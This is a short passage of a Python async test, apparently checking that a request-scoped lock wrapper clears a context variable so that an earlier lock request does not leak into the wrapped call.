        assert policy._LOCK_ASKED.get() is not None

    async def scenario():
        wrapped = loop._lock_request_scoped(turn)
        policy.note_lock_asked("sleep")                 # left by something earlier in this task
        await wrapped()
        return policy._LOCK_ASKED.get()
    assert asyncio.run(scenario()) is None
